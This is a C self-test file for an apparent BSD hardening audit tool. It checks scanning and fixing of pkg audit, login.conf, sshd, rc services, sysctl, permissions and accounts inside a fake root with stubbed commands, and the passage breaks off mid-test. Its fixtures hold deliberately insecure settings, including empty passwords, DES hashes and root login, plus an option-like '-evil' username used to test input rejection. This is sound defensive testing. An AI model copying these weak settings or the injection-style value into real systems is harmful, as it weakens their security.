/* selftest_fix20261212o_c.c — deep11 分片 C（BSD）回归自检。
 * 覆盖 C-P1-1..10、C-P2-1..10 与建议 7/8/9 的 BSD 部分：全部在
 * mkdtemp 假根（CCS_AUDIT_ROOT）+ PATH 假桩（pkg/sysctl/sysrc/
 * service/rcctl/pfctl/cap_mkdb）下直调 bsd_checks scan/fix，
 * 平台经 eng_probe_inject_os 注入（FreeBSD/OpenBSD/NetBSD）。
 * BSD 无真机：本组只验证静态解析与假根闭环，不宣称真机语义。
 * runtime 组；Linux 宿主可跑（BSD 表直调，不经 CLI 选表）。 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>
#include <utime.h>

#include "selftest.h"
#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/core/schema.h"
#include "../src/vendor/bsd/checks.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[1024];
static char g_root[PATH_MAX + 64]; /* deep20: 消 format-truncation 警告 */
static char g_stub[PATH_MAX + 64];
static int g_case = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int fix20261212o_c_selftest_failures(void) { return g_fail; }
int fix20261212o_c_selftest_skips(void) { return g_skip; }

static void wfile_n(const char *path, const void *content, size_t n)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "o_c: cannot write %s\n", path); exit(1); }
    if (n) fwrite(content, 1, n, f);
    fclose(f);
}
static void wfile(const char *path, const char *content)
{
    wfile_n(path, content, strlen(content));
}
static char *rfile(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n < 0) { fclose(f); return NULL; }
    char *buf = xmalloc((size_t)n + 1);
    if (n > 0 && fread(buf, 1, (size_t)n, f) != (size_t)n) {
        free(buf); fclose(f); return NULL;
    }
    buf[n] = '\0';
    fclose(f);
    return buf;
}

/* 新用例：独立假根 + 桩目录 + 配置；os 注入。cfg 可为 NULL（空配置）。 */
static void setup_case(OsKind os, const char *cfg)
{
    g_case++;
    snprintf(g_root, sizeof(g_root), "%s/case%d/root", g_sandbox, g_case);
    snprintf(g_stub, sizeof(g_stub), "%s/case%d/stub", g_sandbox, g_case);
    mkdir_p(g_root, 0755);
    mkdir_p(g_stub, 0755);
    ccs_enable_test_root_hooks();
    setenv("CCS_AUDIT_ROOT", g_root, 1);
    char *np = str_fmt("%s:/usr/bin:/bin", g_stub);
    setenv("PATH", np, 1);
    free(np);
    unsetenv("USER");
    unsetenv("SUDO_USER");
    eng_probe_inject_os(os);
    cfg_reset();
    if (cfg) {
        char *cp = str_fmt("%s/case%d/ccs.conf", g_sandbox, g_case);
        wfile(cp, cfg);
        if (cfg_load(cp) != 0) { fprintf(stderr, "o_c: cfg_load failed\n"); exit(1); }
        free(cp);
    }
    ccs_fix_skip_reason_clear();
}

static void wroot(const char *rel, const char *content)
{
    char *p = str_fmt("%s%s", g_root, rel);
    wfile(p, content);
    free(p);
}
static void wroot_mode(const char *rel, const char *content, mode_t mode)
{
    char *p = str_fmt("%s%s", g_root, rel);
    wfile(p, content);
    chmod(p, mode);
    free(p);
}
static char *rroot(const char *rel)
{
    char *p = str_fmt("%s%s", g_root, rel);
    char *c = rfile(p);
    free(p);
    return c;
}
static void stub(const char *name, const char *script)
{
    char *p = str_fmt("%s/%s", g_stub, name);
    wfile(p, script);
    chmod(p, 0755);
    free(p);
}

static const struct check_item *find_check(const char *id)
{
    for (int i = 0; i < bsd_checks_count; i++)
        if (strcmp(bsd_checks[i].id, id) == 0) return &bsd_checks[i];
    return NULL;
}
static struct findings scan_id(const char *id)
{
    struct findings f = {0};
    const struct check_item *it = find_check(id);
    if (!it) { fprintf(stderr, "o_c: no check %s\n", id); exit(1); }
    it->scan(&f);
    return f;
}
static int has(struct findings *f, int status, const char *substr)
{
    for (int i = 0; i < f->n; i++)
        if (f->v[i].status == status && (!substr || strstr(f->v[i].detail, substr)))
            return 1;
    return 0;
}
static int count_status(struct findings *f, int status)
{
    int n = 0;
    for (int i = 0; i < f->n; i++) if (f->v[i].status == status) n++;
    return n;
}
/* fix dry-run：返回 fix rc，log_out 为动作清单文本（调用方 free）。 */
static int fix_dry(const char *id, char **log_out)
{
    const struct check_item *it = find_check(id);
    FILE *tmp = tmpfile();
    struct txn *t = txn_new(NULL, id, 1);
    txn_set_log(t, tmp);
    ccs_fix_skip_reason_clear();
    int rc = it->fix(t);
    txn_commit(t);
    txn_free(t);
    fflush(tmp);
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    *log_out = sb.buf ? sb.buf : xstrdup("");
    return rc;
}
/* fix 真执行（假根内）：返回 fix rc；commit 失败时 *commit_rc 非 0。 */
static int fix_exec(const char *id, int *commit_rc)
{
    const struct check_item *it = find_check(id);
    char *bk = str_fmt("%s/case%d/backup", g_sandbox, g_case);
    mkdir_p(bk, 0700);
    FILE *tmp = tmpfile();
    struct txn_round *round = txn_round_begin(bk, tmp);
    struct txn *t = txn_new(round, id, 0);
    txn_set_log(t, tmp);
    ccs_fix_skip_reason_clear();
    int rc = it->fix(t);
    int crc = txn_commit(t);
    if (commit_rc) *commit_rc = crc;
    txn_free(t);
    txn_round_end(round);
    fclose(tmp);
    free(bk);
    return rc;
}

/* ---- C-P1-1 / C-P2-10 / 建议9：pkg audit 解析、新鲜度、NetBSD ---- */
static void test_pkg_audit(void)
{
    setup_case(OS_FREEBSD, NULL);
    wroot("/var/db/pkg/vuln.xml", "<vulnxml/>\n");
    stub("pkg",
         "#!/bin/sh\n"
         "if [ \"$1\" = audit ]; then\n"
         "  echo 'curl-8.0 is vulnerable:'\n"
         "  echo '1 problem(s) in 1 installed package(s) found.'\n"
         "  exit 1\n"
         "fi\n"
         "exit 0\n");
    struct findings f = scan_id("bsd_pkg_audit");
    CHECK(has(&f, F_FAIL, "curl"));
    CHECK(!has(&f, F_PASS, "未发现已知漏洞"));
    findings_free(&f);

    stub("pkg",
         "#!/bin/sh\n"
         "if [ \"$1\" = audit ]; then\n"
         "  echo '0 problem(s) in 0 installed package(s) found.'\n"
         "  exit 0\n"
         "fi\n"
         "exit 0\n");
    f = scan_id("bsd_pkg_audit");
    CHECK(has(&f, F_PASS, "未发现已知漏洞"));
    findings_free(&f);

    /* rc 非零且输出不可解析：绝不 PASS */
    stub("pkg", "#!/bin/sh\necho 'something odd'\nexit 1\n");
    f = scan_id("bsd_pkg_audit");
    CHECK(!has(&f, F_PASS, NULL));
    CHECK(count_status(&f, F_UNSUPPORTED) >= 1);
    findings_free(&f);

    /* vulnxml 过期：WARN 明示，不冒充新鲜 */
    stub("pkg",
         "#!/bin/sh\n"
         "if [ \"$1\" = audit ]; then echo '0 problem(s) in 0 installed package(s) found.'; exit 0; fi\n"
         "exit 0\n");
    {
        char *p = str_fmt("%s/var/db/pkg/vuln.xml", g_root);
        struct utimbuf tb;
        tb.actime = tb.modtime = time(NULL) - 90 * 86400;
        utime(p, &tb);
        free(p);
    }
    f = scan_id("bsd_pkg_audit");
    CHECK(has(&f, F_WARN, "vulnxml"));
    findings_free(&f);

    /* 待更新包（pkg version 本地目录）：WARN 明示（C-P2-10） */
    stub("pkg",
         "#!/bin/sh\n"
         "if [ \"$1\" = audit ]; then echo '0 problem(s) in 0 installed package(s) found.'; exit 0; fi\n"
         "if [ \"$1\" = version ]; then echo 'curl-8.0 <'; echo 'openssl-3.0 <'; exit 0; fi\n"
         "exit 0\n");
    f = scan_id("bsd_pkg_audit");
    CHECK(has(&f, F_WARN, "待更新"));
    findings_free(&f);

    /* NetBSD：明确 UNSUPPORTED，不跑不存在的 pkg audit 冒充 */
    setup_case(OS_NETBSD, NULL);
    f = scan_id("bsd_pkg_audit");
    CHECK(count_status(&f, F_UNSUPPORTED) >= 1);
    CHECK(!has(&f, F_PASS, NULL));
    findings_free(&f);
}

/* ---- C-P1-2 / C-P2-1：login.conf 记录解析 ---- */
static void test_login_conf(void)
{
    setup_case(OS_FREEBSD, NULL);
    /* 注释强值 + daemon 强值冒充 default 弱值：必须 FAIL */
    wroot("/etc/login.conf",
          "# example: :minpasswordlen=20: :passwordtime=30d: :passwd_format=sha512:\n"
          "daemon:\\\n"
          "\t:minpasswordlen=20:\\\n"
          "\t:passwordtime=30d:\\\n"
          "\t:passwd_format=sha512:\n"
          "default:\\\n"
          "\t:minpasswordlen=6:\\\n"
          "\t:passwordtime=0d:\\\n"
          "\t:passwd_format=DES:\n");
    struct findings f = scan_id("bsd_login_conf");
    CHECK(has(&f, F_FAIL, "minpasswordlen=6"));
    CHECK(has(&f, F_FAIL, "passwordtime"));
    CHECK(has(&f, F_FAIL, "DES"));
    findings_free(&f);

    /* fix 真执行：改 default 不改注释，弱哈希一并修，复扫收敛 */
    stub("cap_mkdb", "#!/bin/sh\nexit 0\n");
    int crc = -1;
    int rc = fix_exec("bsd_login_conf", &crc);
    CHECK(rc == 0);
    CHECK(crc == 0);
    char *c = rroot("/etc/login.conf");
    CHECK(c && strstr(c, "# example: :minpasswordlen=20:") != NULL);
    CHECK(c && strstr(c, ":minpasswordlen=14:") != NULL);
    CHECK(c && strstr(c, ":passwordtime=90d:") != NULL);
    CHECK(c && strstr(c, ":passwd_format=sha512:") != NULL);
    CHECK(c && strstr(c, "DES") == NULL);
    free(c);
    f = scan_id("bsd_login_conf");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);

    /* tc 继承：default 经 tc 取 base 强值 → PASS */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/login.conf",
          "base:\\\n"
          "\t:minpasswordlen=16:\\\n"
          "\t:passwordtime=60d:\\\n"
          "\t:passwd_format=sha512:\n"
          "default:\\\n"
          "\t:tc=base:\n");
    f = scan_id("bsd_login_conf");
    CHECK(count_status(&f, F_FAIL) == 0);
    CHECK(has(&f, F_PASS, "minpasswordlen=16"));
    findings_free(&f);

    /* 他类弱覆盖（staff 弱于基线）单独 FAIL；值解析严格 */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/login.conf",
          "default:\\\n"
          "\t:minpasswordlen=14abc:\\\n"
          "\t:passwordtime=90d:\\\n"
          "\t:passwd_format=sha512:\n"
          "staff:\\\n"
          "\t:minpasswordlen=8:\n");
    f = scan_id("bsd_login_conf");
    CHECK(has(&f, F_FAIL, "14abc"));
    CHECK(has(&f, F_FAIL, "staff"));
    findings_free(&f);

    /* default 缺失：fix 返回 2 明示无法自动修，不报成功 */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/login.conf", "daemon:\\\n\t:minpasswordlen=20:\n");
    char *log = NULL;
    rc = fix_dry("bsd_login_conf", &log);
    CHECK(rc == 2);
    free(log);
}

/* ---- C-P1-7 / C-P2-2：sshd Include/Match/生效值 ---- */
static void test_sshd(void)
{
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/ssh/sshd_config",
          "Include /etc/ssh/sshd_config.d/*.conf\n"
          "PermitRootLogin no\n"
          "PermitEmptyPasswords no # trailing comment\n"
          "X11Forwarding no\n"
          "MaxAuthTries 0\n"
          "PasswordAuthentication yes\n");
    wroot("/etc/ssh/sshd_config.d/10-weak.conf", "PermitRootLogin yes\n");
    struct findings f = scan_id("bsd_sshd_baseline");
    CHECK(has(&f, F_FAIL, "PermitRootLogin=yes"));
    CHECK(has(&f, F_PASS, "PermitEmptyPasswords"));
    CHECK(has(&f, F_FAIL, "MaxAuthTries"));
    CHECK(has(&f, F_WARN, "PasswordAuthentication"));
    findings_free(&f);

    /* 仅 Match 内有强值：全局缺失 → FAIL；fix 写全局段并收敛 */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/ssh/sshd_config",
          "Port 22\n"
          "Match User alice\n"
          "    PermitRootLogin no\n"
          "    PermitEmptyPasswords no\n"
          "    X11Forwarding no\n"
          "    MaxAuthTries 2\n");
    f = scan_id("bsd_sshd_baseline");
    CHECK(has(&f, F_FAIL, "PermitRootLogin"));
    findings_free(&f);
    int crc = -1;
    int rc = fix_exec("bsd_sshd_baseline", &crc);
    CHECK(rc == 0);
    char *c = rroot("/etc/ssh/sshd_config");
    CHECK(c && strstr(c, "PermitRootLogin no") != NULL);
    /* 全局键须出现在 Match 之前 */
    { const char *a=strstr(c?c:"","PermitRootLogin no"),*b=strstr(c?c:"","Match User"); CHECK(a&&b&&a<b); }
    free(c);
    f = scan_id("bsd_sshd_baseline");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);
}

/* ---- C-P1-4/5/6 / 建议7/8：rc 映射、引号、末值、OS 形态、运行时分派 ---- */
static void test_rc_services(void)
{
    /* FreeBSD 回退解析（无 sysrc/service 桩，engine 查询失败）：
     * 带引号 YES、重复行末值、nfsd→nfs_server、telnetd→inetd */
    setup_case(OS_FREEBSD,
               "[bsd.services]\ndeny_services = ftpd nfsd telnetd rpcbind\n");
    wroot("/etc/defaults/rc.conf",
          "ftpd_enable=\"NO\"\nnfs_server_enable=\"NO\"\ninetd_enable=\"NO\"\nrpcbind_enable=\"NO\"\n");
    wroot("/etc/rc.conf",
          "ftpd_enable=\"NO\"\n"
          "ftpd_enable=\"YES\"\n"
          "nfs_server_enable='YES'\n"
          "inetd_enable=\"YES\" # telnet via inetd\n");
    wroot("/etc/rc.d/ftpd", "#!/bin/sh\n");
    wroot("/etc/rc.d/nfsd", "#!/bin/sh\n");
    wroot("/etc/rc.d/inetd", "#!/bin/sh\n");
    wroot("/etc/rc.d/rpcbind", "#!/bin/sh\n");
    struct findings f = scan_id("bsd_rc_services");
    CHECK(has(&f, F_FAIL, "ftpd"));
    CHECK(has(&f, F_FAIL, "nfsd"));
    CHECK(has(&f, F_FAIL, "inetd"));
    CHECK(!has(&f, F_FAIL, "rpcbind"));
    findings_free(&f);

    /* defaults YES 被 rc.conf NO 覆盖：不 FAIL */
    setup_case(OS_FREEBSD, "[bsd.services]\ndeny_services = ftpd\n");
    wroot("/etc/defaults/rc.conf", "ftpd_enable=\"YES\"\n");
    wroot("/etc/rc.conf", "ftpd_enable=\"NO\"\n");
    wroot("/etc/rc.d/ftpd", "#!/bin/sh\n");
    f = scan_id("bsd_rc_services");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);

    /* 不存在的服务：UNSUPPORTED，不冒充已禁用 PASS */
    setup_case(OS_FREEBSD, "[bsd.services]\ndeny_services = nosuchsvc\n");
    wroot("/etc/rc.conf", "");
    f = scan_id("bsd_rc_services");
    CHECK(count_status(&f, F_UNSUPPORTED) >= 1);
    CHECK(!has(&f, F_PASS, "nosuchsvc"));
    findings_free(&f);

    /* OpenBSD：rpcbind→portmap，rc.conf.local 的 _flags 形态 */
    setup_case(OS_OPENBSD, "[bsd.services]\ndeny_services = rpcbind ftpd\n");
    wroot("/etc/rc.conf.local", "portmap_flags=\nftpd_flags=NO\n");
    wroot("/etc/rc.d/portmap", "#!/bin/sh\n");
    wroot("/etc/rc.d/ftpd", "#!/bin/sh\n");
    f = scan_id("bsd_rc_services");
    CHECK(has(&f, F_FAIL, "portmap"));
    CHECK(!has(&f, F_FAIL, "ftpd"));
    findings_free(&f);

    /* NetBSD：<svc>=YES 形态（无 _enable 后缀） */
    setup_case(OS_NETBSD, "[bsd.services]\ndeny_services = nfsd rpcbind\n");
    wroot("/etc/defaults/rc.conf", "nfsd=NO\nrpcbind=NO\n");
    wroot("/etc/rc.conf", "nfsd=YES\n");
    wroot("/etc/rc.d/nfsd", "#!/bin/sh\n");
    wroot("/etc/rc.d/rpcbind", "#!/bin/sh\n");
    f = scan_id("bsd_rc_services");
    CHECK(has(&f, F_FAIL, "nfsd"));
    CHECK(!has(&f, F_FAIL, "rpcbind"));
    findings_free(&f);

    /* 运行时分派（APE 同路）：注入 FreeBSD + sysrc/service 桩，
     * nfsd 经 service rcvar 求真变量 nfs_server_enable */
    setup_case(OS_FREEBSD, NULL);
    stub("service",
         "#!/bin/sh\n"
         "if [ \"$1\" = nfsd ] && [ \"$2\" = rcvar ]; then echo nfs_server_enable; exit 0; fi\n"
         "if [ \"$1\" = nfsd ] && [ \"$2\" = status ]; then exit 1; fi\n"
         "exit 1\n");
    stub("sysrc",
         "#!/bin/sh\n"
         "if [ \"$1\" = -n ] && [ \"$2\" = nfs_server_enable ]; then echo YES; exit 0; fi\n"
         "exit 1\n");
    CHECK(eng_service(ENGSVC_IS_ENABLED, "nfsd", NULL) == 0);
    CHECK(eng_service(ENGSVC_IS_ACTIVE, "nfsd", NULL) == 1);
    CHECK(eng_service(ENGSVC_IS_ENABLED, "nosuchsvc", NULL) < 0);
    CHECK(eng_service(ENGSVC_IS_ACTIVE, "nosuchsvc", NULL) < 0);

    /* OpenBSD rcctl 运行时分派 + 不存在区分 */
    setup_case(OS_OPENBSD, NULL);
    stub("rcctl",
         "#!/bin/sh\n"
         "if [ \"$1\" = ls ]; then printf 'portmap\\nsshd\\n'; exit 0; fi\n"
         "if [ \"$1\" = get ] && [ \"$2\" = portmap ]; then echo on; exit 0; fi\n"
         "if [ \"$1\" = check ] && [ \"$2\" = portmap ]; then exit 1; fi\n"
         "exit 1\n");
    CHECK(eng_service(ENGSVC_IS_ENABLED, "portmap", NULL) == 0);
    CHECK(eng_service(ENGSVC_IS_ACTIVE, "portmap", NULL) == 1);
    CHECK(eng_service(ENGSVC_IS_ENABLED, "rpcbind", NULL) < 0);

    /* pf 运行时分派（C-P2-10） */
    setup_case(OS_FREEBSD, NULL);
    stub("pfctl", "#!/bin/sh\necho 'Status: Enabled'; exit 0\n");
    CHECK(eng_fw_rule(ENGFW_STATUS, NULL) == 0);
    stub("pfctl", "#!/bin/sh\necho 'Status: Disabled'; exit 0\n");
    CHECK(eng_fw_rule(ENGFW_STATUS, NULL) == 1);
}

/* ---- C-P2-3：sysctl 缺失汇总、持久化、OS 基线 ---- */
static void test_sysctl(void)
{
    setup_case(OS_FREEBSD,
               "[bsd.sysctl]\nparams = security.bsd.see_other_uids=0 net.inet.tcp.blackhole=2\n");
    stub("sysctl",
         "#!/bin/sh\n"
         "if [ \"$1\" = -n ]; then\n"
         "  case \"$2\" in\n"
         "    security.bsd.see_other_uids) echo 0; exit 0;;\n"
         "    net.inet.tcp.blackhole) echo 2; exit 0;;\n"
         "  esac\n"
         "  exit 1\n"
         "fi\n"
         "exit 0\n");
    /* 运行时对、落盘反值（重复键末行生效）→ FAIL */
    wroot("/etc/sysctl.conf",
          "security.bsd.see_other_uids=0\n"
          "net.inet.tcp.blackhole=2\n"
          "net.inet.tcp.blackhole=0\n");
    struct findings f = scan_id("bsd_sysctl");
    CHECK(has(&f, F_FAIL, "net.inet.tcp.blackhole"));
    findings_free(&f);
    int crc = -1;
    int rc = fix_exec("bsd_sysctl", &crc);
    CHECK(rc == 0);
    char *c = rroot("/etc/sysctl.conf");
    CHECK(c && strstr(c, "net.inet.tcp.blackhole=0") == NULL);
    CHECK(c && strstr(c, "net.inet.tcp.blackhole=2") != NULL);
    free(c);
    f = scan_id("bsd_sysctl");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);

    /* 全部键不存在：WARN 汇总，无 PASS 行冒充全部符合 */
    setup_case(OS_FREEBSD, "[bsd.sysctl]\nparams = no.such.key=1 other.key=2\n");
    stub("sysctl", "#!/bin/sh\nexit 1\n");
    f = scan_id("bsd_sysctl");
    CHECK(count_status(&f, F_PASS) == 0);
    CHECK(count_status(&f, F_WARN) >= 1);
    findings_free(&f);

    /* OpenBSD 基线键不同：转发开启 FAIL */
    setup_case(OS_OPENBSD, NULL);
    stub("sysctl",
         "#!/bin/sh\n"
         "if [ \"$1\" = -n ]; then\n"
         "  case \"$2\" in\n"
         "    net.inet.ip.forwarding) echo 1; exit 0;;\n"
         "    net.inet6.ip6.forwarding) echo 0; exit 0;;\n"
         "    kern.securelevel) echo 1; exit 0;;\n"
         "  esac\n"
         "  exit 1\n"
         "fi\n"
         "exit 0\n");
    wroot("/etc/sysctl.conf",
          "net.inet.ip.forwarding=1\nnet.inet6.ip6.forwarding=0\n");
    f = scan_id("bsd_sysctl");
    CHECK(has(&f, F_FAIL, "net.inet.ip.forwarding"));
    CHECK(!has(&f, F_WARN, "security.bsd"));
    findings_free(&f);
}

/* ---- C-P1-8：core_perms 缺失/更严/软链/坏配置 ---- */
static void test_core_perms(void)
{
    setup_case(OS_FREEBSD, NULL);
    struct findings f = scan_id("bsd_core_perms");
    CHECK(has(&f, F_FAIL, "缺失"));
    CHECK(!has(&f, F_PASS, "0 个文件"));
    findings_free(&f);

    /* 更严 mode（0600 < 0644 基线）PASS，fix 不放宽 */
    setup_case(OS_FREEBSD, "[bsd.permissions]\nfile_modes = /etc/passwd:644\n");
    wroot_mode("/etc/passwd", "root:*:0:0::/root:/bin/sh\n", 0600);
    f = scan_id("bsd_core_perms");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);
    char *log = NULL;
    int rc = fix_dry("bsd_core_perms", &log);
    CHECK(strstr(log, "chmod") == NULL);
    free(log);

    /* 更宽 mode FAIL，fix chmod 到不宽于基线 */
    wroot_mode("/etc/passwd", "root:*:0:0::/root:/bin/sh\n", 0666);
    f = scan_id("bsd_core_perms");
    CHECK(has(&f, F_FAIL, "/etc/passwd"));
    findings_free(&f);
    log = NULL;
    rc = fix_dry("bsd_core_perms", &log);
    CHECK(rc == 0);
    CHECK(strstr(log, "chmod") != NULL);
    free(log);

    /* 符号链接：FAIL 且 fix 绝不 chmod 链接（不跟随改目标） */
    setup_case(OS_FREEBSD, "[bsd.permissions]\nfile_modes = /etc/rc.conf:644\n");
    wroot_mode("/etc/rc.conf.real", "x=1\n", 0777);
    {
        char *a = str_fmt("%s/etc/rc.conf.real", g_root);
        char *b = str_fmt("%s/etc/rc.conf", g_root);
        if (symlink(a, b) != 0) { g_fail++; printf("FAIL symlink\n"); }
        free(a); free(b);
    }
    f = scan_id("bsd_core_perms");
    CHECK(has(&f, F_FAIL, "符号链接"));
    findings_free(&f);
    log = NULL;
    rc = fix_dry("bsd_core_perms", &log);
    CHECK(strstr(log, "chmod") == NULL);
    CHECK(rc == 2);
    free(log);

    /* 坏 file_modes：scan FAIL 明示，fix 不排 chmod 0 */
    setup_case(OS_FREEBSD, "[bsd.permissions]\nfile_modes = /etc/passwd:abc\n");
    wroot_mode("/etc/passwd", "root:*:0:0::/root:/bin/sh\n", 0644);
    f = scan_id("bsd_core_perms");
    CHECK(has(&f, F_FAIL, "file_modes"));
    findings_free(&f);
    log = NULL;
    rc = fix_dry("bsd_core_perms", &log);
    CHECK(strstr(log, "chmod 0") == NULL);
    free(log);
}

/* ---- C-P1-3/10 / C-P2-6：账户、master.passwd、护栏 ---- */
static const char *ACCT_PASSWD =
    "root:*:0:0:Charlie Root:/root:/bin/csh\n"
    "toor:*:0:0:Bourne-again Superuser:/root:/bin/sh\n"
    "daemon:*:1:1:Owner of many system processes:/root:/usr/sbin/nologin\n"
    "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
    "alice:*:1003:0:Alice:/home/alice:/bin/sh\n";
static void test_accounts(void)
{
    setup_case(OS_FREEBSD,
               "[bsd.accounts]\nexpected_users = bob alice\nwheel_members = bob\n");
    wroot("/etc/passwd", ACCT_PASSWD);
    wroot("/etc/group", "wheel:*:0:root,bob\nbob:*:1002:\nalice:*:1003:\n");
    /* bob 空口令、alice DES 弱哈希、toor 锁定 */
    wroot("/etc/master.passwd",
          "root:$6$salt$hash:0:0::0:0:Charlie Root:/root:/bin/csh\n"
          "toor:*:0:0::0:0:Bourne-again Superuser:/root:/bin/sh\n"
          "daemon:*:1:1::0:0:daemon:/root:/usr/sbin/nologin\n"
          "bob::1002:1002::0:0:Bob:/home/bob:/bin/sh\n"
          "alice:ab1CdEfGhIjKl:1003:0::0:0:Alice:/home/alice:/bin/sh\n");
    struct findings f = scan_id("bsd_accounts_baseline");
    CHECK(has(&f, F_FAIL, "bob"));
    CHECK(has(&f, F_FAIL, "空口令"));
    CHECK(has(&f, F_FAIL, "alice"));
    /* toor 锁定：WARN 不是 FAIL（stock 不恒红） */
    CHECK(has(&f, F_WARN, "toor"));
    CHECK(!has(&f, F_FAIL, "toor"));
    /* alice 主组 wheel 基线外：FAIL 明示 */
    CHECK(has(&f, F_FAIL, "alice"));
    findings_free(&f);

    /* master.passwd 读不到：UNSUPPORTED 明示，不冒充已查 */
    setup_case(OS_FREEBSD, "[bsd.accounts]\nexpected_users = bob alice\n");
    wroot("/etc/passwd", ACCT_PASSWD);
    wroot("/etc/group", "wheel:*:0:root,bob\n");
    f = scan_id("bsd_accounts_baseline");
    CHECK(count_status(&f, F_UNSUPPORTED) >= 1);
    findings_free(&f);

    /* wheel 主组成员 fix：无安全自动动作 → 返回 2 + skip 原因，不报成功 */
    setup_case(OS_FREEBSD,
               "[bsd.accounts]\nexpected_users = bob alice\nwheel_members = bob\n");
    wroot("/etc/passwd", ACCT_PASSWD);
    wroot("/etc/group", "wheel:*:0:root,bob\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "toor:*:0:0::0:0:toor:/root:/bin/sh\n"
          "bob:$6$s$h:1002:1002::0:0:Bob:/home/bob:/bin/sh\n"
          "alice:$6$s$h:1003:0::0:0:Alice:/home/alice:/bin/sh\n");
    char *log = NULL;
    int rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(rc == 2);
    CHECK(ccs_fix_skip_reason() != NULL);
    free(log);

    /* group 表成员摘除：默认无门不摘；双门开且非唯一管理员才摘 */
    setup_case(OS_FREEBSD,
               "[bsd.accounts]\nexpected_users = bob eve\nwheel_members = bob\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
          "eve:*:1004:1004:Eve:/home/eve:/bin/sh\n");
    wroot("/etc/group", "wheel:*:0:root,bob,eve\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "bob:$6$s$h:1002:1002::0:0:Bob:/home/bob:/bin/sh\n"
          "eve:$6$s$h:1004:1004::0:0:Eve:/home/eve:/bin/sh\n");
    log = NULL;
    rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(strstr(log, "/etc/group") == NULL);
    free(log);

    setup_case(OS_FREEBSD,
               "[core]\ndestructive = true\n"
               "[bsd.accounts]\nexpected_users = bob eve\nwheel_members = bob\n"
               "remove_wheel_members = true\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
          "eve:*:1004:1004:Eve:/home/eve:/bin/sh\n");
    wroot("/etc/group", "wheel:*:0:root,bob,eve\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "bob:$6$s$h:1002:1002::0:0:Bob:/home/bob:/bin/sh\n"
          "eve:$6$s$h:1004:1004::0:0:Eve:/home/eve:/bin/sh\n");
    int crc = -1;
    rc = fix_exec("bsd_accounts_baseline", &crc);
    CHECK(rc == 0);
    char *g = rroot("/etc/group");
    CHECK(g && strstr(g, "eve") == NULL);
    CHECK(g && strstr(g, "bob") != NULL);
    free(g);

    /* 唯一管理员保护：eve 是唯一非 root wheel 成员，双门开也不摘 */
    setup_case(OS_FREEBSD,
               "[core]\ndestructive = true\n"
               "[bsd.accounts]\nexpected_users = eve\nwheel_members = bob\n"
               "remove_wheel_members = true\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "eve:*:1004:1004:Eve:/home/eve:/bin/sh\n");
    wroot("/etc/group", "wheel:*:0:root,eve\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "eve:$6$s$h:1004:1004::0:0:Eve:/home/eve:/bin/sh\n");
    log = NULL;
    rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(strstr(log, "/etc/group") == NULL);
    free(log);

    /* 重复用户名 / uid999 可登录 / uid>=1000 nologin 服务账户 / 非法期望名 */
    setup_case(OS_FREEBSD, "[bsd.accounts]\nexpected_users = bob -evil\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
          "bob:*:1005:1005:Bob2:/home/bob2:/bin/sh\n"
          "svc999:*:999:999:Svc:/nonexistent:/bin/sh\n"
          "portsvc:*:1001:1001:Port:/nonexistent:/usr/sbin/nologin\n");
    /* deep14 G：组表完整性判定要求主组齐全，夹具补齐各主组 */
    wroot("/etc/group", "wheel:*:0:root,bob\nbob:*:1002:\n"
          "bob2:*:1005:\nsvc999:*:999:\nportsvc:*:1001:\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "bob:$6$s$h:1002:1002::0:0:Bob:/home/bob:/bin/sh\n");
    f = scan_id("bsd_accounts_baseline");
    CHECK(has(&f, F_FAIL, "重复用户名"));
    CHECK(has(&f, F_FAIL, "svc999"));
    CHECK(!has(&f, F_FAIL, "portsvc"));
